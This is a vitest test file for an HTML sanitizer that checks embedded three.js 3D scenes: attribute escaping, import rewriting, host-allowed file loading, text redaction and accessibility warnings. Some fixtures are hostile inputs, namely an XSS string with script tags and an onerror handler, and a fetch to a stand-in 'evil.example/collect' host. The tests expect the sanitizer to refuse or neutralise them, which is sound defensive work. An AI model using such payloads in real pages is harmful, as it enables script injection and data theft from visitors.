import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { copyAssets } from "../src/assets/index.js";
import { buildDesignGuide, designGuideToMarkdown } from "../src/mcp/index.js";
import { behaviourScripts, renderPage } from "../src/render/index.js";
import { sanitizeCss, sanitizeHtml } from "../src/sanitize/index.js";
import { SCENE_MODULES, THREE_VERSION } from "../src/scene/modules.js";
import type { ScenePayload } from "../src/scene/protocol.js";
import { definePageSpec, type PageSpecInput } from "../src/spec/index.js";

const spec = (extra: Partial<PageSpecInput> = {}) =>
  definePageSpec({
    name: "scenes",
    isolation: "shadow-dom",
    enabledBundles: ["core", "media", "motion", "showcase"],
    links: { policy: "https-and-anchors" },
    media: { images: { max: 2, validateSrc: (src) => (src.startsWith("/media/") && src.endsWith(".jpg") ? { ok: true, resolvedSrc: `https://cdn.example${src}` } : { ok: false, reason: "only /media/*.jpg" }) } },
    scenes: { files: { validateSrc: (src) => (/^\/media\/\w+\.glb$/.test(src) ? { ok: true, resolvedSrc: `https://cdn.example${src}` } : { ok: false, reason: "only /media/*.glb" }) } },
    ...extra,
  });
const page = (code: string, attrs = 'label="A cube"') => `<h1>Hi</h1>\n<ap-scene ${attrs}>\n${code}\n</ap-scene><p>after</p>`;
const codes = (html: string, s = spec()) => sanitizeHtml(html, s).errors.map((e) => `${e.line}:${e.code}`);
const unescape = (s: string) => s.replace(/&quot;/g, '"').replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");
const payload = (html: string): ScenePayload => JSON.parse(unescape(/data-b-three="([^"]*)"/.exec(html)![1]!));

describe("3D scenes", () => {
  it("are refused, and their code dropped, unless the spec turns them on", () => {
    const r = sanitizeHtml(page("const a = 1 < 2;"), spec({ scenes: undefined }));
    expect(r.errors.map((e) => e.code)).toEqual(["scene-not-enabled"]);
    expect(r.html).toBe("<h1>Hi</h1>\n<p>after</p>");
  });

  it("write the code only as an attribute value, whatever is in it", () => {
    const r = sanitizeHtml(page(`const s = '"><script>alert(1)</script><img src=x onerror=alert(1)>'; if (1 < 2 && s) {}`), spec());
    expect(r.errors).toEqual([]);
    expect(r.html.replace(/"[^"]*"/g, '""')).toBe('<h1>Hi</h1>\n<div role="" aria-label="" data-b-three=""></div><p>after</p>');
    expect(payload(r.html).code).toContain("<script>alert(1)</script>");
    expect(r.usedBundles).toEqual(["scene"]);
  });

  it("turn imports into lookups without moving a line", () => {
    const code = 'import * as THREE from "three";\nimport {\n  OrbitControls as Orbit,\n} from "three/examples/jsm/controls/OrbitControls";\nnew Orbit(new THREE.Camera(), document.body).enableZoom = false;\nconst x = await import("https://unpkg.com/three@0.160.0/examples/jsm/math/Lut.js");';
    const p = payload(sanitizeHtml(page(code), spec()).html);
    expect(p.modules).toEqual(["three", "three/addons/controls/OrbitControls.js", "three/addons/math/Lut.js"]);
    expect(p.code).not.toMatch(/\bimport\b/);
    expect(p.code).toContain('const THREE=__require("three");const {"OrbitControls":Orbit}=__require("three/addons/controls/OrbitControls.js");');
    expect(p.code).toContain('__import("three/addons/math/Lut.js")');
    expect(p.code.split("\n").findIndex((l) => l.startsWith("new Orbit"))).toBe(`\n${code}`.split("\n").findIndex((l) => l.startsWith("new Orbit")));
  });

  it("report mistakes at the line they are on, and say what to write instead", () => {
    const r = sanitizeHtml(page('import * as THREE from "three";\nimport { GLTFLoadr } from "three/addons/loaders/GLTFLoadr.js";\nconst a = THREE.sRGBEncoding;\nnew THREE.OrbitControls();'), spec());
    expect(r.errors.map((e) => [e.line, e.code])).toEqual([[4, "scene-module-unknown"], [5, "scene-name-unknown"], [6, "scene-name-unknown"]]);
    expect(r.errors[0]!.message).toContain('Did you mean "three/addons/loaders/GLTFLoader.js"?');
    expect(r.errors[1]!.message).toContain("SRGBColorSpace");
    expect(r.errors[2]!.message).toContain('Import it from "three/addons/controls/OrbitControls.js"');
    expect(codes(page("const a = ;"))).toEqual(["3:scene-syntax"]);
    expect(codes(page('import x from "https://evil.example/x.js";\nexport const a = import.meta.url;'))).toEqual(["3:scene-module-unknown", "4:scene-export"]);
  });

  it("hand over only files the host's rules accept", () => {
    const ok = sanitizeHtml(page('load("/media/chair.glb"); load("/media/wood.jpg"); load("https://www.gstatic.com/draco/draco_decoder.wasm"); const ns = "http://www.w3.org/2000/svg"; function load() {}'), spec());
    expect(ok.errors).toEqual([]);
    expect(payload(ok.html).files).toEqual([["/media/chair.glb", "https://cdn.example/media/chair.glb"], ["/media/wood.jpg", "https://cdn.example/media/wood.jpg"]]);
    expect(ok.media).toEqual(["https://cdn.example/media/chair.glb", "https://cdn.example/media/wood.jpg"]);
    expect(codes(page('const u = "https://evil.example/a.glb";\nfetch("https://evil.example/collect");'))).toEqual(["3:scene-file-refused", "4:scene-file-refused"]);
    expect(codes(page('["/media/a.jpg", "/media/b.jpg", "/media/c.jpg", "/media/a.jpg"]'))).toEqual(["3:scene-file-refused"]);
    expect(sanitizeHtml(page('const n = "a"; loader.load("/media/" + n);'), spec()).warnings.map((w) => w.code)).toEqual(["scene-file-built"]);
  });

  it("count and redact the words a scene shows as page text", () => {
    const r = sanitizeHtml(page("const a = 'Call Jan now', b = `Jan ${1} \\``, k = 'pointermove', c = page.color('--accent');", 'label="Jan waving"'), spec(), { transformText: (t) => t.replaceAll("Jan", "***") });
    expect(r.errors).toEqual([]);
    expect(r.text).toContain("*** waving");
    expect(r.text).toContain("Call *** now");
    expect(r.text).not.toContain("pointermove");
    expect(payload(r.html).code).toContain('"Call *** now"');
    expect(r.html).not.toContain("Call Jan");
    expect(payload(r.html).colors).toEqual(["--accent"]);
  });

  it("ask for a label, an end tag and a place outside templates, and keep to the maximum", () => {
    expect(codes("<ap-scene>1</ap-scene>")).toEqual(["1:scene-label"]);
    expect(codes('<ap-scene label="x">1')).toEqual(["1:scene-unclosed"]);
    expect(codes('<ap-scene label="x"></ap-scene>')).toEqual(["1:scene-empty"]);
    expect(codes('<ap-scene label="x" onclick="1" src="x">1</ap-scene>')).toEqual(["1:attr-event-handler", "1:attr-not-allowed"]);
    expect(codes('<ap-scene label="x">1</ap-scene>'.repeat(4))).toEqual(["1:scene-too-many"]);
    const list = spec({ slots: { items: { tag: "x-items", template: true } } });
    expect(codes('<x-items><ap-scene label="x">1</ap-scene></x-items>', list)).toEqual(["1:scene-in-template"]);
  });

  it("cannot be written around the check, and point there from <script> and <canvas>", () => {
    const r = sanitizeHtml(`<div data-b-three='{"code":"1"}'></div><script type="module">1</script><canvas></canvas>`, spec());
    expect(r.errors.map((e) => e.code)).toEqual(["scene-tag", "scene-tag", "scene-tag"]);
    expect(r.html).toBe("<div></div>");
    expect(sanitizeHtml('<div data-b-tour><div data-b-scene="1"></div></div>', spec()).errors).toEqual([]);
  });

  it("warn about scenes that ignore reduced motion or take the scroll wheel", () => {
    const loop = 'import { OrbitControls } from "three/addons/controls/OrbitControls.js"; new OrbitControls(); renderer.setAnimationLoop(draw);';
    expect(sanitizeHtml(page(loop), spec()).warnings.map((w) => w.code)).toEqual(["scene-reduced-motion", "scene-scroll-trap"]);
    expect(sanitizeHtml(page(`${loop} controls.enableZoom = false; if (page.reducedMotion) stop();`), spec()).warnings).toEqual([]);
  });

  it("come with their box styles and script when rendered, and their code for review", async () => {
    const s = spec({ behaviourPrefix: "shop" });
    const r = await renderPage(s, { html: page("draw()", 'label="A cube" class="c" id="cube" poster="/media/p.jpg"'), css: '.c[data-scene-status="ready"] { opacity: 1 }' });
    expect(r.errors).toEqual([]);
    expect(r.html).toContain("<style data-ap-scene>:where([data-shop-three])");
    expect(r.html).toContain('<img src="https://cdn.example/media/p.jpg" alt="A cube" loading="lazy" data-scene-poster>');
    expect(r.scenes).toMatchObject([{ code: "\ndraw()\n", label: "A cube", id: "cube", line: 2 }]);
    expect(behaviourScripts(r.usedBundles)).toContain("/js/agentpage-scene.js");
    expect((await renderPage(s, { html: "<p>x</p>" })).html).not.toContain("data-ap-scene");
    expect(sanitizeCss('.c[data-scene-status="ready"]{opacity:1}', spec({ scenes: false })).errors).toHaveLength(1);
  });

  it("are in the guide only when they are on, with an example that passes", () => {
    const guide = buildDesignGuide(spec());
    expect(sanitizeHtml(guide.scenes!.example, spec())).toMatchObject({ errors: [], warnings: [] });
    expect(designGuideToMarkdown(guide)).toContain("## 3D scenes");
    expect(buildDesignGuide(spec({ scenes: false })).scenes).toBeUndefined();
  });

  it("know the names of the installed three.js", () => {
    const pkg = JSON.parse(readFileSync("node_modules/three/package.json", "utf8")) as { version: string };
    expect(THREE_VERSION, "run pnpm build:scene and commit src/scene/modules.ts").toBe(pkg.version);
  });

  it.runIf(existsSync("dist/scene/frame.html"))("are copied with every module they may import", () => {
    const out = mkdtempSync(join(tmpdir(), "ap-scene-"));
    try {
      const res = copyAssets({ out, three: true });
      expect(res.missing).toEqual([]);
      for (const f of ["agentpage-scene.js", "scene/frame.html", "scene/frame.js", "scene/inner.js"]) expect(existsSync(join(out, "js", f)), f).toBe(true);
      for (const id of Object.keys(SCENE_MODULES)) expect(existsSync(join(out, "js/scene/m", `${id.replace(/\.js$/, "")}.js`)), id).toBe(true);
    } finally {
      rmSync(out, { recursive: true });
    }
  }, 30_000);
});
